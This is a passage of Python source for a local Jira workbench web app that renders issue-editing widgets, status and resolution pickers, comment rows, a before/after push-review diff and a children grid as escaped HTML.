        # convention) reads as "none" rather than looking like a generic/
        # broken default icon indistinguishable from a real value.
        if not value and empty_icon_html is not None:
            return empty_icon_html
        return _icon_span(value, icon_map, default_icon)

    def option_row(option: str) -> str:
        label = html.escape(option) or "(none)"
        selected_class = " selected" if option == current else ""
        return (
            f'<div class="icon-select-option{selected_class}" role="option" data-value="{html.escape(option)}" '
            f'onclick="jiraWbIconSelect(this)">{icon_for(option)}<span>{label}</span></div>'
        )

    trigger_label_html = f"<span>{html.escape(current) or '(none)'}</span>" if show_trigger_label else ""
    options_html = "".join(option_row(option) for option in display_options)
    return f"""
    <form method="post" action="{action}">
      <input type="hidden" name="field" value="{html.escape(field)}">
      <input type="hidden" name="value" value="{html.escape(current)}">
      {extra_hidden}
      <div class="icon-select">
        <button type="button" class="icon-select-trigger" onclick="jiraWbIconToggle(this)">
          {icon_for(current)}{trigger_label_html}
        </button>
        <div class="icon-select-menu" role="listbox">{options_html}</div>
      </div>
    </form>
    """


def _pill_html(
    value: str, icon_html: str = "", *, removable: bool = False, compact: bool = False, label: str | None = None
) -> str:
    """compact=True renders the icon/avatar with no visible text label at
    all -- just a native `title` tooltip carrying it -- for the handful of
    row-trigger fields (Type, Priority, Assignee) narrow enough that a
    label would either get clipped or spill into the next column; every
    other pill (including these same fields' own dropdown *options*, via
    _pill_select_options_template_html, which never goes compact) still
    shows its label normally.

    label overrides the displayed text (Parent's own value is a bare issue
    key, submitted as-is, but shown as its emoji type + summary -- see
    _parent_pill_options) -- the tooltip/remove-click JSON still carry the
    real `value`, never the label, since that's what actually gets
    submitted/matched."""
    escaped = html.escape(label if label is not None else value) or "(none)"
    remove_html = ""
    if removable:
        value_json = html.escape(json.dumps(value), quote=True)
        remove_html = (
            f'<span class="pill-remove" role="button" tabindex="0" '
            f'onclick="event.stopPropagation(); jiraWbPillRemove(this, {value_json})">&times;</span>'
        )
    if compact:
        return f'<span class="pill" title="{escaped}">{icon_html}{remove_html}</span>'
    return f'<span class="pill">{icon_html}<span>{escaped}</span>{remove_html}</span>'


def _pill_select_options_template_html(
    template_id: str,
    options: list[str],
    *,
    icon_map: dict[str, tuple[str, str]] | None = None,
    default_icon: tuple[str, str] | None = None,
    empty_icon_html: str | None = None,
    icon_renderer: Callable[[str], str] | None = None,
    single: bool,
    groups: list[tuple[str, list[str]]] | None = None,
    label_map: dict[str, str] | None = None,
) -> str:
    """The Items list's one shared dropdown option list -- rendered once
    per distinct (field, project) pair into an inert <template> (see
    ensure_icon_template), cloned into a row's own menu lazily on first
    open (jiraWbPillPopulate, PILL_SELECT_SCRIPT). Never bakes in a
    selected/checked state -- the same template is cloned into many rows
    with different current values, so that's applied per-row at open time
    instead, from that row's own data-current attribute.

    groups (Fix Version only, see fix_version_groups_for) renders section
    headers -- "Released"/"Unreleased" -- ahead of their own options,
    matching Jira's own Fix Version dropdown look, instead of one flat
    list; `options` is ignored when `groups` is given (still computed by
    the caller as the flattened equivalent, harmlessly unused here).

    label_map overrides an option's displayed text (keyed by its own
    value) -- Parent's own option values are bare issue keys, but shown as
    "emoji + summary" (see _parent_pill_options), the one field migrated
    to this widget so far where the submitted value and the displayed text
    were never the same string to begin with."""

    def icon_for(value: str) -> str:
        if icon_renderer is not None:
            return icon_renderer(value)
        if not value and empty_icon_html is not None:
            return empty_icon_html
        if icon_map is None and default_icon is None:
            return ""
        return _icon_span(value, icon_map or {}, default_icon or ("", "currentColor"))

    def option_row(option: str) -> str:
        label_text = (label_map or {}).get(option, option)
        label = html.escape(label_text) or "(none)"
        escaped = html.escape(option)
        label_attr = html.escape(label_text.strip().lower())
        # No checkbox, either mode -- a checkbox suggested you had to hit
        # that exact target, when the whole row has always been the click
        # target; a plain row (hover highlight + a checkmark once selected,
        # see .pill-select-option.selected) reads as one clickable option
        # instead of a form control. Single-select sets the value
        # (jiraWbPillOptionClick); multi-select toggles membership
        # (jiraWbPillMultiToggle) -- both submit immediately, same
        # auto-submit-on-change convention the checkbox's own onchange used.
        handler = "jiraWbPillOptionClick" if single else "jiraWbPillMultiToggle"
        return (
            f'<div class="pill-select-option" role="option" data-value="{escaped}" data-label="{label_attr}" '
            f'onclick="{handler}(this)">{icon_for(option)}<span>{label}</span></div>'
        )

    if groups is not None:
        options_html = "".join(
            f'<div class="pill-select-group-header">{html.escape(label)}</div>'
            + "".join(option_row(option) for option in group_options)
            for label, group_options in groups
            if group_options
        )
    else:
        options_html = "".join(option_row(option) for option in options)
    return f'<template id="tpl-{html.escape(template_id)}">{options_html}</template>'


def _pill_select_div_html(
    current: list[str],
    template_id: str,
    *,
    single: bool,
    pill_icon_html: Callable[[str], str] | None = None,
    pill_label: Callable[[str], str] | None = None,
    value_field_name: str = "value",
    on_select: str | None = None,
    placeholder: str = "(none)",
    container_attrs: str = "",
    compact: bool = False,
) -> str:
    """The actual `.pill-select` markup, with no enclosing <form> of its
    own -- see _pill_select_row_trigger_html for the normal case (one
    field, one form), and _status_pill_widget_html for the one case that
    needs two of these (status + a conditionally-revealed resolution)
    sharing a single <form> instead of two independent ones."""
    pills_html = (
        "".join(
            _pill_html(
                value,
                pill_icon_html(value) if pill_icon_html else "",
                removable=not single,
                compact=compact,
                label=pill_label(value) if pill_label else None,
            )
            for value in current
            if value
        )
        if any(current)
        else f'<span class="pill-select-empty">{html.escape(placeholder)}</span>'
    )
    hidden_value_input = (
        f'<input type="hidden" name="{html.escape(value_field_name)}" value="{html.escape(current[0] if current else "")}">'
        if single
        else ""
    )
    current_json = html.escape(json.dumps([value for value in current if value]), quote=True)
    on_select_attr = f' data-on-select="{html.escape(on_select)}"' if on_select else ""
    return f"""
      {hidden_value_input}
      <div class="pill-select" data-options-key="{html.escape(template_id)}" data-current="{current_json}"
           data-mode="{"single" if single else "multi"}" data-value-field="{html.escape(value_field_name)}"{on_select_attr}{container_attrs}>
        <div class="pill-select-trigger" role="button" tabindex="0" onclick="jiraWbPillToggle(this)">
          <span class="pill-select-pills">{pills_html}</span>
        </div>
        <div class="pill-select-menu" role="listbox">
          <input type="text" class="pill-select-filter" placeholder="Filter…" oninput="jiraWbPillFilter(this)"
                 onclick="event.stopPropagation()">
          <div class="pill-select-options"></div>
        </div>
      </div>
    """


def _pill_select_row_trigger_html(
    action: str,
    field: str | None,
    current: list[str],
    template_id: str,
    *,
    single: bool,
    pill_icon_html: Callable[[str], str] | None = None,
    pill_label: Callable[[str], str] | None = None,
    value_field_name: str = "value",
    on_select: str | None = None,
    placeholder: str = "(none)",
    extra_hidden: str = "",
    compact: bool = False,
) -> str:
    """The per-row half of the Items list's unified dropdown, once its
    option list has moved into a shared _pill_select_options_template_html
    template -- current value(s) shown as pills (rendered here, using each
    value's own icon -- cheap, bounded by how many values THIS row
    actually has, not the full option list), a form posting the real
    value(s), and an empty menu populated lazily on first open (see
    PILL_SELECT_SCRIPT).

    single=False renders plain clickable option rows in the shared template
    (jiraWbPillMultiToggle rebuilds the posted "value" inputs from scratch
    on every toggle -- see jiraWbPillSetMultiValues, no native checkboxes)
    and each pill gets a removable "x". single=True renders one hidden
    input named value_field_name (not
    always literally "value" -- the status widget reuses this same
    component with name="status"/"resolution" for its own route/on_select
    hook) that a click updates before submitting. field=None skips the
    generic hidden "field" input entirely -- the status/resolution route,
    unlike /items/{key}/fields, has no use for a field/value pair at all.
    compact=True (Type/Priority/Assignee) drops the trigger's own visible
    text label in favor of a title tooltip -- see _pill_html -- these
    columns are narrow enough that a label either clips or spills into the
    next column.
    """
    field_hidden = f'<input type="hidden" name="field" value="{html.escape(field)}">' if field is not None else ""
    div_html = _pill_select_div_html(
        current,
        template_id,
        single=single,
        pill_icon_html=pill_icon_html,
        pill_label=pill_label,
        value_field_name=value_field_name,
        on_select=on_select,
        placeholder=placeholder,
        compact=compact,
    )
    return f"""
    <form method="post" action="{action}">
      {field_hidden}
      {extra_hidden}
      {div_html}
    </form>
    """


def _icon_select_bare_html(
    name: str,
    options: list[str],
    current: str,
    icon_map: dict[str, tuple[str, str]],
    default_icon: tuple[str, str],
    *,
    empty_icon_html: str | None = None,
    auto_submit: bool = False,
    required: bool = False,
) -> str:
    """Same custom listbox as _icon_select_editor_html, but with no <form>
    of its own -- for the New Issue page, where every field already lives
    together in one shared <form> (unlike the Detail/Items-list widgets,
    each of which independently POSTs to its own route), so the hidden
    input is named directly after the real field instead of going through
    a generic field/value pair. auto_submit reloads the whole page on
    selection (Type: picking a different type needs to reveal that type's
    own fields); without it, selecting an option just updates the trigger
    in place (jiraWbIconSelectBare in ICON_SELECT_SCRIPT), since nothing
    else on the page depends on it until the Create button is pressed.
    `required` is set as a plain HTML attribute for jiraWbValidateRequired
    to read -- the browser itself ignores `required` on a hidden input, so
    this is a JS-only marker, not real constraint validation."""
    display_options = list(options)
    if current not in display_options:
        display_options = [current, *display_options]

    def icon_for(value: str) -> str:
        if not value and empty_icon_html is not None:
            return empty_icon_html
        return _icon_span(value, icon_map, default_icon)

    def option_row(option: str) -> str:
        label = html.escape(option) or "(none)"
        selected_class = " selected" if option == current else ""
        return (
            f'<div class="icon-select-option{selected_class}" role="option" data-value="{html.escape(option)}" '
            f'onclick="jiraWbIconSelectBare(this)">{icon_for(option)}<span>{label}</span></div>'
        )

    trigger_label = html.escape(current) or "(none)"
    options_html = "".join(option_row(option) for option in display_options)
    required_attr = " required" if required else ""
    return f"""
    <div class="icon-select" data-auto-submit="{"1" if auto_submit else "0"}">
      <input type="hidden" name="{html.escape(name)}" value="{html.escape(current)}"{required_attr}>
      <button type="button" class="icon-select-trigger" onclick="jiraWbIconToggle(this)">
        {icon_for(current)}<span>{trigger_label}</span>
      </button>
      <div class="icon-select-menu" role="listbox">{options_html}</div>
    </div>
    """


def _text_editor_html(
    action: str,
    field: str,
    current: str,
    *,
    multiline: bool = False,
    extra_hidden: str = "",
    preserve_list_scroll: bool = False,
) -> str:
    # No Save button -- click into the field, edit, click away, it's saved
    # (onblur submits the form), matching Jira's own inline-field-editing
    # behavior rather than a separate confirm step. This is a deliberate,
    # broader use of JavaScript than the rest of this app's pages (which
    # stick to zero or a couple of onchange="submit" selects) -- justified
    # here specifically because every field on this page is a real Jira
    # write the user explicitly asked to behave like Jira's own click-to-
    # edit-and-it's-saved UX, not a filter/display toggle.
    # this.defaultValue is the original (pre-edit) value for both <input>
    # and <textarea> natively -- comparing against it means clicking into a
    # field and back out without changing anything doesn't create a shadow
    # edit (set_field would otherwise mark the issue "changed" for a no-op).
    submit = "jiraWbSubmitField(this.form)" if preserve_list_scroll else "this.form.submit()"
    on_blur = f'onblur="if(this.value!==this.defaultValue){submit}"'
    if multiline:
        input_html = f'<textarea name="value" rows="6" style="width: 100%;" {on_blur}>{html.escape(current)}</textarea>'
    else:
        input_html = f'<input type="text" name="value" value="{html.escape(current)}" style="width: 100%;" {on_blur}>'
    return f"""
    <form method="post" action="{action}">
      <input type="hidden" name="field" value="{html.escape(field)}">
      {extra_hidden}
      {input_html}
    </form>
    """


def _field_editor_html(
    jira_dir: Path,
    config: WorkbenchConfig,
    key: str,
    field: str,
    project: str | None,
    issue: dict[str, Any],
    component_field: str | None,
    is_component_field_native: bool,
    project_scoped_items: list[dict[str, Any]],
) -> str:
    action = f"/items/{html.escape(key)}/fields"
    fields = as_dict(issue.get("fields"))
    is_multi_value = field == _MULTI_VALUE_ONLY_FIELD or (field == "components" and is_component_field_native)
    if is_multi_value:
        if field == "labels":
            options = [label for label, _ in label_counts(project_scoped_items)]
        else:
            # component_counts is pure local observation (unlike
            # _active_component_options, this native-multi-value editor has
            # no refreshed-cache source to prefer) -- still needs the same
            # archived-component exclusion so an archived one can't be
            # freshly assigned here either.
            archived = archived_component_names(jira_dir, project) if project else set()
            options = [
                name
                for name, _ in component_counts(project_scoped_items)
                if name != "_unassigned" and name.strip().lower() not in archived
            ]
        current = _current_multi_values(fields, field)
        return _tag_input_editor_html(action, field, options, current)

    current_value = editable_field_value(issue, field)
    if field == "type":
        options = _project_scoped_options(project_scoped_items, "type")
        if options:
            return _icon_select_editor_html(action, field, options, current_value, TYPE_ICONS_SVG, DEFAULT_TYPE_ICON_SVG)
    elif field == "priority":
        options = _project_scoped_priority_options(project_scoped_items)
        if options:
            return _icon_select_editor_html(
                action,
                field,
                options,
                current_value,
                PRIORITY_ICONS_SVG,
                DEFAULT_TYPE_ICON_SVG,
                empty_icon_html=NO_PRIORITY_ICON_HTML,
            )
    elif field == "assignee":
        assignee_options = (
            _active_assignee_options(jira_dir, config, project, project_scoped_items)
            if project
            else _project_scoped_options(project_scoped_items, "assignee")
        )
        options = ["(unassigned)", *assignee_options]
        assignee_name = current_value or "(unassigned)"
        return _icon_select_editor_html(
            action,
            field,
            options,
            assignee_name,
            icon_renderer=_assignee_icon_renderer(assignee_name, avatar_url(fields.get("assignee"))),
            show_trigger_label=False,
        )
    elif field == component_field:
        # Both the native "components" field (single-select branch only
        # reached when there's no custom field configured for this
        # project) and a configured custom component field share the same
        # flat "component" key on an enriched manifest item.
        options = (
            _active_component_options(jira_dir, project, component_field, project_scoped_items)
            if project
            else _project_scoped_options(project_scoped_items, "component")
        )
        if options:
            if current_value and current_value not in options:
                options = [current_value, *options]
            return _detail_pill_field_html(action, field, options, current_value, "detailComponent")
    elif field == "parent":
        options = selectable_field_options(
            jira_dir,
            field,
            component_field,
            current_issue=issue,
            project=project,
            component=hierarchy_component(issue, component_field),
            version_filters_by_component=config.version_filters_by_component,
        )
        values, labels = _parent_pill_options(options)
        if current_value and current_value not in values:
            values.append(current_value)
            labels[current_value] = current_value
        return _detail_pill_field_html(action, "parent", values, current_value, "detailParent", label_map=labels)
    elif field == "fixVersions":
        # Same fix_version_groups the Items list's own fixVersion widget
        # calls (render_items_page's fix_version_groups_for) -- both pages
        # now offer the exact same Released/Unreleased-grouped options the
        # exact same way, instead of this page going through
        # selectable_field_options' own separate (ungrouped, released-
        # hidden-by-default) logic.
        observed = {version for scoped_item in project_scoped_items for version in (scoped_item.get("fixVersions") or [])}
        groups = fix_version_groups(jira_dir, project, observed) if project else []
        # A real (if rare) issue can carry more than one fix version --
        # current_value above is editable_field_value's own comma-joined
        # string of ALL of them, which would collapse a multi-valued issue
        # down to just one on the next save. _current_multi_values keeps
        # them as a real list instead.
        return _detail_pill_multi_field_html(
            action, field, _current_multi_values(fields, field), "detailFixVersions", groups=groups
        )
    return _text_editor_html(action, field, current_value, multiline=field == "description")


def _status_pill_widget_html(
    action: str,
    status_template_id: str,
    current_status: str,
    done_statuses: list[str],
    resolution_template_id: str,
    *,
    extra_hidden: str = "",
) -> str:
    """The unified pill-select version of the status widget -- shared by
    the Items list (_status_pill_widget_html called directly, per-project
    templates) and the Detail page (_status_pill_form_html, its own
    inline-embedded templates) -- auto-submits on a plain status change
    but reveals a resolution picker first for a transition into a
    Done-category status (see STATUS_PILL_SCRIPT's jiraWbStatusSelected),
    composed from two _pill_select_div_html instances sharing one <form>
    instead of two native <select>s, since status and resolution submit
    together."""
    done_json = html.escape(json.dumps(done_statuses), quote=True)
    status_div = _pill_select_div_html(
        [current_status] if current_status else [],
        status_template_id,
        single=True,
        value_field_name="status",
        on_select="jiraWbStatusSelected",
        container_attrs=f' data-done="{done_json}"',
    )
    resolution_div = _pill_select_div_html(
        [],
        resolution_template_id,
        single=True,
        value_field_name="resolution",
        on_select="jiraWbStatusSubmit",
        placeholder="Resolution…",
    )
    return f"""
    <form method="post" action="{action}">
      {extra_hidden}
      {status_div}
      <span class="resolution-picker" style="display: none;">
        {resolution_div}
      </span>
      <span data-status-save-message role="status" hidden>Saving locally… This may wait for a sync to finish.</span>
    </form>
    """


def _status_pill_form_html(
    jira_dir: Path,
    key: str,
    issue: dict[str, Any],
    project_scoped_items: list[dict[str, Any]],
    resolution_options: list[str],
) -> str:
    """Detail-page counterpart to the Items list's own status pill widget
    -- there's only ever one item on this page, so its own <template>s are
    embedded inline right alongside the widget instead of being deduped/
    shared across rows the way the Items list's ensure_pill_template
    registry does."""
    fields = as_dict(issue.get("fields"))
    current_status = display_name(fields.get("status"))
    status_options = _project_scoped_options(project_scoped_items, "status")
    if current_status and current_status not in status_options:
        status_options = [current_status, *status_options]
    categories = observed_status_category_map(jira_dir, issue_project_key(issue))
    done_statuses = [status for status in status_options if categories.get(status) == "done"]
    # A leading "" entry (rendered as "(none)" by the shared template
    # renderer's own empty-label fallback) lets a status transition to
    # Done submit with no resolution, or clear one already set -- same
    # convention the Items list's own resolution_options already carries
    # (see render_items_page).
    resolution_template_options = ["", *resolution_options]
    status_template = _pill_select_options_template_html("detailStatus", status_options, single=True)
    resolution_template = _pill_select_options_template_html("detailResolution", resolution_template_options, single=True)
    widget = _status_pill_widget_html(
        f"/items/{html.escape(key)}/status", "detailStatus", current_status, done_statuses, "detailResolution"
    )
    return status_template + resolution_template + widget


def _comment_row_html(key: str, row: dict[str, str]) -> str:
    comment_id = html.escape(row["id"])
    action_base = f"/items/{html.escape(key)}/comments/{comment_id}"
    state = row["state"]
    if state == "pending-delete":
        delete_label, note = "Undo delete", " -- queued for deletion on next push"
    elif state == "local-new":
        delete_label, note = "Discard", " -- not yet pushed"
    elif state == "edited":
        delete_label, note = "Delete", " -- edited locally, not yet pushed"
    else:
        delete_label, note = "Delete", ""
    escaped_body = html.escape(row["body"])
    return f"""
    <div class="comment-row" style="border-bottom: 1px solid #8885; padding: 8px 0;">
      <p><strong>{html.escape(row["author"])}</strong> {html.escape(row["created"])}{note}</p>
      <form method="post" action="{action_base}/edit">
        <textarea name="body" rows="3" style="width: 100%;"
          onblur="if(this.value!==this.defaultValue)this.form.submit()">{escaped_body}</textarea>
      </form>
      <form method="post" action="{action_base}/delete" onsubmit="return confirm('{delete_label} this comment?')">
        <button type="submit">{delete_label}</button>
      </form>
    </div>
    """


# Standard-field display labels for the human-friendly push-review diff
# (_human_friendly_diff_html) -- a custom/component field not in this dict
# falls back to config.effective_component_field's own resolution (see
# that function) or, failing that, whatever load_field_names has cached,
# or the raw field id as a last resort.
_DIFF_FIELD_LABELS = {
    "summary": "Summary",
    "description": "Description",
    "type": "Type",
    "status": "Status",
    "priority": "Priority",
    "assignee": "Assignee",
    "reporter": "Reporter",
    "fixVersions": "Fix versions",
    "components": "Component",
    "labels": "Labels",
    "parent": "Parent",
}


def _diff_display_value(value: Any) -> str:
    """Turns either shape a field's value ever appears in -- Jira's own raw
    JSON (e.g. {"name": "High"}, [{"name": "3.4.0"}, ...]) or a shadow's
    already-encoded edit (view.py's encode_edit_value: plain strings,
    {"name": ...}/{"value": ...}/{"key": ...}, or lists of either) -- into
    one plain display string, the same "before" and "after" can be
    compared side by side without the reader needing to know which shape
    they're looking at."""
    if value is None:
        return "(none)"
    if isinstance(value, dict):
        for name_key in ("name", "value", "key", "displayName"):
            found = value.get(name_key)
            if found:
                return str(found)
        return "(none)"
    if isinstance(value, list):
        parts = [_diff_display_value(item) for item in value]
        parts = [part for part in parts if part and part != "(none)"]
        return ", ".join(parts) if parts else "(none)"
    text = str(value).strip()
    return text or "(none)"


def _diff_field_label(jira_dir: Path, config: WorkbenchConfig, project: str | None, field: str) -> str:
    if field in _DIFF_FIELD_LABELS:
        return _DIFF_FIELD_LABELS[field]
    if project and config.effective_component_field(project) == field:
        return "Component"
    cached_name = load_field_names(jira_dir).get(field)
    return cached_name or field


def _human_friendly_diff_html(jira_dir: Path, config: WorkbenchConfig, key: str) -> str:
    """The push-review page's own diff rendering -- deliberately separate
    from shadow.py's render_diff (still used as-is by the Detail page's
    "Local diff" and the `jira-wb shadow diff` CLI command, where a
    unified-diff-of-pretty-printed-JSON is exactly the right format for a
    terminal). A browser reader isn't served by "---/+++/@@" unified-diff
    syntax wrapped around raw JSON for what's usually a one-word field
    change -- this instead shows one row per changed field with plain
    Before/After display values (reusing _diff_display_value so both
    Jira's raw JSON shapes and a shadow's encoded-edit shapes render the
    same way), plus comments/resolution as plain sentences."""
    shadow = load_shadow(jira_dir, key)
    if shadow is None:
        return "<p>No local changes.</p>"
    issue = read_json(issue_path(jira_dir, key))
    if not isinstance(issue, dict):
        return "<p>Could not read the local issue file.</p>"
    project = issue_project_key(issue)

    sections = []
    fields = shadow.get("fields", {})
    if isinstance(fields, dict) and fields:
        rows = []
        for field in sorted(fields):
            label = html.escape(_diff_field_label(jira_dir, config, project, field))
            before = html.escape(_diff_display_value(field_value(issue, field)))
            after = html.escape(_diff_display_value(fields[field]))
            rows.append(
                f"<tr><th>{label}</th><td class=\"diff-before\">{before}</td>"
                f'<td class="diff-after">{after}</td></tr>'
            )
        sections.append(
            '<table class="diff-table"><thead><tr><th>Field</th><th>Before</th><th>After</th></tr></thead>'
            f"<tbody>{''.join(rows)}</tbody></table>"
        )

    # list_comments (not shadow["comments"] directly -- that only ever
    # holds this issue's *new* local comments, not edits/deletes against
    # already-synced ones) is what derives the real local-new/edited/
    # pending-delete/synced classification (see its own docstring); only
    # the non-"synced" rows represent something this push will actually
    # change.
    comment_state_labels = {"local-new": "New comment", "edited": "Edited comment", "pending-delete": "Comment queued for deletion"}
    comment_items = [
        f"<li>{html.escape(comment_state_labels[row['state']])}: {html.escape(row['body'])}</li>"
        for row in list_comments(jira_dir, key, shadow)
        if row.get("state") in comment_state_labels
    ]
    if comment_items:
        sections.append(f"<p><strong>Comments:</strong></p><ul>{''.join(comment_items)}</ul>")

    link_items = []
    for link in shadow_links(shadow):
        target = html.escape(str(link.get("key", "")))
        link_type = html.escape(str(link.get("type", "")))
        source, other = (html.escape(key), f'<a href="/items/{target}">{target}</a>')
        if link.get("direction", "outward") != "outward":
            source, other = other, html.escape(key)
        try:
            target_summary = str(as_dict(load_issue(jira_dir, str(link.get("key", ""))).get("fields")).get("summary") or "")
        except ViewError:
            target_summary = ""  # target not synced locally: the key alone still says where it points
        title = f" &mdash; {html.escape(target_summary)}" if target_summary else ""
        link_items.append(f"<li>New link: {source} {link_type} &rarr; {other}{title}</li>")
    if link_items:
        sections.append(f"<p><strong>Links:</strong></p><ul>{''.join(link_items)}</ul>")

    status_change = shadow.get("statusChange")
    if isinstance(status_change, dict):
        resolution = status_change.get("resolution")
        if resolution:
            sections.append(f"<p><strong>Resolution:</strong> {html.escape(str(resolution))}</p>")

    return "".join(sections) or "<p>No local changes.</p>"


def _children_grid_html(
    jira_dir: Path,
    config: WorkbenchConfig,
    key: str,
    issue: dict[str, Any],
    children: list[dict[str, Any]],
) -> tuple[str, str, bool]:
    """The Detail page's Children section: the same inline-editable grid
    the Items list renders (via _ItemRowRenderer), with every row edit
    returning to this parent's own Detail page, plus a "+" that opens New
    Issue prefilled with this issue as the parent.

    Returns (section_html, tail_html, any_editable): tail_html carries the
    shared pill-option <template>s and the scroll-restore script, emitted
    once at the end of the page; any_editable tells the caller the page
    needs PILL_SELECT_SCRIPT + STATUS_PILL_SCRIPT."""
    fields = as_dict(issue.get("fields"))
    project = issue_project_key(issue)
    # Jira's hierarchy stops at sub-tasks: nothing can be parented under
    # one, so neither the section nor its "+" makes sense there.
    can_have_children = not as_dict(fields.get("issuetype")).get("subtask")
    if not children and not can_have_children:
        return "", "", False

    escaped_key = html.escape(key)
    add_child_html = ""
    if can_have_children and project and not is_project_read_only(jira_dir, project):
        # "epic" (not just "parent") so New Issue also prefills component/
        # fix version/priority/assignee from this issue, the same defaults
        # the Items list's epic-lane "+" already gives; new_issue_page sets
        # parent from it too.
        new_child_href = "/items/new?" + urlencode({"project": project, "epic": key, "return_to": f"/items/{key}"})
        add_child_html = (
            f' <a href="{html.escape(new_child_href)}" class="new-issue-fab-small" '
            f'title="Create a new child issue under {escaped_key}">+</a>'
        )

    renderer = _ItemRowRenderer(jira_dir, config, f"/items/{key}")
    rows = []
    for child in children:
        child_key = display_name(child.get("key"))
        child_project = issue_project_key(child)
        item = next(
            (
                candidate
                for candidate in (renderer.project_scoped_items_for(child_project) if child_project else [])
                if candidate.get("key") == child_key
            ),
            None,
        )
        if item is None:
            # Synced on disk but not (yet) in the SQLite index (the next
            # sync/`db reindex` fixes that) -- still listed, read-only, from
            # the raw issue rather than silently dropped.
            child_fields = as_dict(child.get("fields"))
            item = {
                "key": child_key,
                "project": child_project,
                "source": "unindexed",
                "type": display_name(child_fields.get("issuetype")),
                "priority": display_name(child_fields.get("priority")),
                "status": display_name(child_fields.get("status")),
                "summary": display_name(child_fields.get("summary")),
                "assignee": display_name(child_fields.get("assignee")),
            }
        rows.append(f"<tr>{renderer.field_cells_html(item)}</tr>")

    table_html = ""
    if rows:
        headers = "".join(f"<th>{html.escape(label)}</th>" for label in _ItemRowRenderer.COLUMN_LABELS)
        # id="items-table" so ROW_EDIT_SCROLL_SCRIPT keeps the scroll
        # position across a row edit's redirect back here, exactly as on the
        # Items list (the Detail page has no other items table).
        table_html = (
            '<table class="items-table children-table" id="items-table">'
            f"{_ItemRowRenderer.colgroup_html()}"
            f"<thead><tr>{headers}</tr></thead><tbody>{''.join(rows)}</tbody></table>"
        )
    section_html = (
        f'<div class="detail-field-full"><label>Children ({len(children)}){add_child_html}</label>{table_html}</div>'
    )
    # The scroll script (like the templates) only serves the inline editors,
    # so a fully read-only grid ships no script at all.
    tail_html = renderer.templates_html() + (ROW_EDIT_SCROLL_SCRIPT if renderer.any_editable else "")
    return section_html, tail_html, renderer.any_editable


def render_item_detail_page(
    jira_dir: Path,
    config: WorkbenchConfig,
    key: str,
    detail: dict[str, Any],
    comment_rows: list[dict[str, str]],
    shadow: dict[str, Any] | None,
    *,
    read_only: bool,
    flash: str | None = None,
    flash_kind: str | None = None,
) -> str:
    issue = detail["issue"]
    fields = as_dict(issue.get("fields"))
    escaped_key = html.escape(key)
    project = issue_project_key(issue)
    component_field = config.effective_component_field(project)
    is_component_field_native = not component_field
    component_editable_key = component_field or "components"

    try:
        project_scoped_items = [item for item in all_items(jira_dir, config) if item.get("project") == project]
    except ViewError:
        project_scoped_items = []

    parent = as_dict(fields.get("parent"))
    parent_key = html.escape(str(parent.get("key", "")))
    parent_link = f'<a href="/items/{parent_key}">{parent_key}</a>' if parent_key else ""

    editable_fields = editable_detail_fields(component_field) if not read_only else set()
    modified_fields = set(as_dict(shadow.get("fields")).keys()) if shadow else set()

    def display_value(field_name: str) -> str:
        value = fields.get(field_name)
        if isinstance(value, dict):
            value = value.get("displayName") or value.get("name") or value.get("value") or value
        if isinstance(value, list):
            value = ", ".join(str(as_dict(v).get("name", v)) for v in value)
        return html.escape(str(value)) if value else ""

    def cell(field_name: str, plain_html: str = "") -> str:
        if field_name in editable_fields:
            return _field_editor_html(
                jira_dir,
                config,
                key,
                field_name,
                project,
                issue,
                component_field,
                is_component_field_native,
                project_scoped_items,
            )
        return plain_html or display_value(field_name)

    def modified_badge(field_key: str | None) -> str:
        # The border-left accent on a modified field's whole container is
        # easy to miss in a dense grid -- this small dot sits right next
        # to the field's own label, so "this differs from Jira" is
        # obvious without having to scan every field for a colored edge.
        if field_key not in modified_fields:
            return ""
        return ' <span class="modified-badge" title="Locally edited, not yet pushed to Jira">●</span>'

    summary_html = cell("summary")
    summary_class = "detail-summary modified" if "summary" in modified_fields else "detail-summary"

    # Editable case renders _icon_select_editor_html (a custom widget --
    # its own icon is built in). Read-only fallback keeps the same
    # icon-beside-text look via _type_icon_cell/_priority_icon_cell (the
    # exact icons the Items list table uses) so both states look
    # consistent with each other and with that table.
    type_field_html = cell(
        "type",
        f'<div style="display:flex;align-items:center;gap:6px;">'
        f'{_type_icon_cell(display_name(fields.get("issuetype")))}{display_value("issuetype")}</div>',
    )
    priority_field_html = cell(
        "priority",
        f'<div style="display:flex;align-items:center;gap:6px;">'
        f'{_priority_icon_cell(display_name(fields.get("priority")))}{display_value("priority")}</div>',
    )
    assignee_field_html = cell(
        "assignee", _avatar_span(display_name(fields.get("assignee")), avatar_url(fields.get("assignee")))
    )

    # Compact grid -- the single-value fields Jira itself shows in a dense
    # "Details" panel rather than one full-width row apiece, which just
    # made the page scroll forever for no reason. Labels gets its own
    # full-width row below since a tag list can run long. field_key is
    # None for read-only-always fields (Reporter) that can never appear in
    # a shadow's own "fields", so they never need the "modified" class.
    grid_fields = [
        ("Type", "type", type_field_html),
        (
            "Status",
            "status",
            _status_pill_form_html(jira_dir, key, issue, project_scoped_items, observed_field_options(jira_dir, "resolution"))
            if "status" in editable_fields
            else display_value("status"),
        ),
        ("Priority", "priority", priority_field_html),
        (
            "Component",
            component_editable_key,
            cell(component_editable_key, html.escape(hierarchy_component(issue, component_field))),
        ),
        ("Assignee", "assignee", assignee_field_html),
        ("Fix versions", "fixVersions", cell("fixVersions")),
        ("Parent", "parent", cell("parent", parent_link)),
    ]
    # Jira's own issue links (Blocks/Is blocked by/Relates to/Duplicates/
    # ...) -- "dependencies" in the broader sense, not just the
    # parent/child hierarchy above. Already part of a regular sync
    # (fields="*all" covers fields.issuelinks), so this needs no extra
    # fetching; one grid row per distinct link phrase, right next to
    # Parent since both are "how this issue relates to others" fields.
    # Never editable here (read-only display only, matching how the CLI's
    # own detail_field_rows treats these) -- managing links isn't wired up
    # in this app yet.
    for phrase, linked_keys in issue_link_groups(issue):
        linked_html = ", ".join(
            f'<a href="/items/{html.escape(linked_key)}">{html.escape(linked_key)}</a>' for linked_key in linked_keys
        )
        grid_fields.append((phrase.capitalize(), None, linked_html))
    # Created/Updated/Resolved each paired with a "who" -- Reporter is
    # real, already-synced data for Created; the other two have no such
    # field on the issue itself (Jira only exposes *when*, never *who*,
    # for an update or a resolution -- see last_changed_by/resolved_by's
    # own docstrings), so those fall back to the date alone when the
    # issue's own embedded changelog can't answer it (too old a sync
    # before expand="changelog" existed, or a changelog with more entries
    # than fit in one page -- see _changelog_histories).
    def dated_who(date_display: str, who: str) -> str:
        return f"{date_display} by {who}" if who else date_display

    created_value = dated_who(format_display_datetime(fields.get("created")), display_value("reporter"))
